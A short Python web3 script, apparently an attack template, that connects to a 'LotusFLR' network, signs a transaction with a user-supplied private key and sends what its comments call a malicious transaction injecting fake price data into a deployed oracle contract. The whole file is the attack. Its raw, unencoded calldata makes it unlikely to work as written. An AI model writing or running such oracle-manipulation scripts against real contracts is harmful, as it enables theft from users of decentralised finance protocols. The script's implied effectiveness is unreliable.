from web3 import Web3

# LotusFLR Network
RPC_URL = "https://rpc.lotusflr.io"  # Replace with the LotusFLR RPC URL
PRIVATE_KEY = "YOUR_PRIVATE_KEY"  # Replace with your wallet private key
TARGET_CONTRACT = "DEPLOYED_CONTRACT_ADDRESS"  # Replace with the deployed Oracle address

web3 = Web3(Web3.HTTPProvider(RPC_URL))

if web3.isConnected():
    print("Connected to LotusFLR")

    # Account setup
    account = web3.eth.account.from_key(PRIVATE_KEY)
    print(f"Using account: {account.address}")

    # Build and send the malicious transaction
    tx = {
        "to": TARGET_CONTRACT,
        "value": 0,
        "gas": 200000,
        "gasPrice": web3.toWei("1", "gwei"),
        "nonce": web3.eth.getTransactionCount(account.address),
        "data": web3.toHex(b"fake_price_data"),  # Simulated data injection
    }

    # Sign and send the transaction
    signed_tx = web3.eth.account.sign_transaction(tx, PRIVATE_KEY)
    tx_hash = web3.eth.sendRawTransaction(signed_tx.rawTransaction)
    print(f"Transaction hash: {web3.toHex(tx_hash)}")

else:
    print("Failed to connect to LotusFLR")
